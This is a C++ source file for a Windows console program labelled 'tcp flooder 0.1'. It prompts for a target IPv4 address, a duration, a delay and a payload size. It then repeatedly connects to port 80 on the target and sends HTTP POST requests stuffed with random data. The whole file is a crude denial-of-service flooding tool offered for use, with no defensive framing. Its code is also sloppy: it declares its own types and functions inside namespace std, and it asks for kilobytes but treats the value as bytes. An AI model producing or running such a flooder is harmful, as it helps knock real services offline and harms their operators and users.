#define WIN32_LEAN_AND_MEAN
#include <random>
#include <iostream>
#include <string>
#include <stdexcept>
#include <cstdint>
#include <chrono>
#include <thread>

#ifdef _WIN32
#include <winsock2.h>
#include <ws2tcpip.h>
#pragma comment(lib, "ws2_32.lib")
#else
#include <arpa/inet.h>
#endif





namespace std {
    struct Networkconfig
    {
        int truepacketdur;
        int truepacketdel;
        uint32_t trueipv4;
        int port = 80;
        int size;
    };
    std::string makePayload(std::size_t size)
    {
        if (size < 64)
            throw std::invalid_argument("Requested size too small");

        const std::string chars =
            "abcdefghijklmnopqrstuvwxyz"
            "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
            "0123456789";

        static thread_local std::mt19937 gen(std::random_device{}());

        std::string prefix =
            "POST / HTTP/1.1\r\n"
            "Host: example.com\r\n"
            "Content-Length: ";

        std::size_t bodySize = 0;
        std::string request;

        for (;;)
        {
            request = prefix + std::to_string(bodySize) +
                "\r\n\r\n";

            if (request.size() > size)
                throw std::invalid_argument("Requested size too small");

            const std::size_t newBodySize = size - request.size();

            if (newBodySize == bodySize)
                break;

            bodySize = newBodySize;
        }

        std::uniform_int_distribution<> dist(
            0, static_cast<int>(chars.size() - 1));

        request.reserve(size);

        for (std::size_t i = 0; i < bodySize; ++i)
            request += chars[dist(gen)];

        return request;
    }

    uint32_t stip(const::std::string& ip_str) {

        struct in_addr addr;
        if (inet_pton(AF_INET, ip_str.c_str(), &addr) != 1) {
            throw std::invalid_argument("Invalid IPv4 address");

        }
        return addr.s_addr;
    }






    Networkconfig MainCli() {
        string Packetdur;
        string packetdel;
        string ipv4;
        Networkconfig config;
        string kbsize;
        while (true) {
            cout << "tcp flooder 0.1\n-----------------------" << endl << "packetduration secconds" << endl;

            cin >> Packetdur;


            try {
                config.truepacketdur = stoi(Packetdur);



            }
            catch (...) {
                cout << "Invalid number" << endl;

                continue;


            }
            //check packetduration

            cout << "what is packet delay milleseconds" << endl;
            cin >> packetdel;

            //check packetdelay
            try {

                config.truepacketdel = stoi(packetdel);


            }
            catch (...) {
                cout << "Invalid number" << endl;
                continue;

            }
            //type ipv4


            cout << "Type target ipv4" << endl;
            cin >> ipv4;


            //ipv4 cheking


            try {
                config.trueipv4 = stip(ipv4);


            }
            catch (...) {
                cout << "Invalid ipv4" << endl;
                continue;

            }
            cout << "type valid payload size in kb least 64" << endl;
            cin >> kbsize;
            try {
                config.size = stoi(kbsize);

            }
            catch (...) {
                cout << "invalid size" << endl;
                continue;

            }

            break;

        }

        return config;
    }

    int tcpmainfunc(Networkconfig config) {
        
        auto endTime = chrono::steady_clock::now()
            + chrono::seconds(config.truepacketdur);

        int lastSecond = config.truepacketdur;

        
        
        
        while (chrono::steady_clock::now() < endTime) {
            int remaining = static_cast<int>(
                chrono::duration_cast<chrono::seconds>(
                    endTime - chrono::steady_clock::now()
                ).count()
                );

            
            //create tcp socket
            SOCKET sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
            if (sock == INVALID_SOCKET) {
                cout << "Socket creation failed" << endl;
                continue;
            }
            sockaddr_in server{};
            server.sin_family = AF_INET;
            server.sin_port = htons(config.port);
            server.sin_addr.s_addr = config.trueipv4;
            // 4. Connect to target
            cout << "Connecting..." << endl;
            if (connect(sock, (sockaddr*)&server, sizeof(server)) == SOCKET_ERROR) {
                cout << "Connection failed (Error: " << WSAGetLastError() << ")" << endl;
                closesocket(sock);
                continue;
            }
            cout << "Connected! Sending packets for " << remaining << "s..." << endl;
            std::string trueipv4instring;
            std::string payload = makePayload(config.size);






            int sent = send(sock, payload.c_str(), static_cast<int>(payload.size()), 0);
            if (sent == SOCKET_ERROR) {
                cout << "Disconnected by server." << endl;
                break;
            }
            this_thread::sleep_for(chrono::milliseconds(config.truepacketdel));




            // 6. Close socket when finished and return to CLI prompt
            closesocket(sock);
            cout << "Done.\n" << endl;
        
        }
        return 0;

        
    }

    }















int main()
{
    WSADATA wsaData;
    int result = WSAStartup(MAKEWORD(2, 2), &wsaData);
    if (result != 0) {
        std::cout << "WSAStartup failed with error: " << result << std::endl;
        return 1;
    }
    std::Networkconfig Mainclient = std::MainCli();
    std::tcpmainfunc(Mainclient);
    WSACleanup();
    return 0;
}
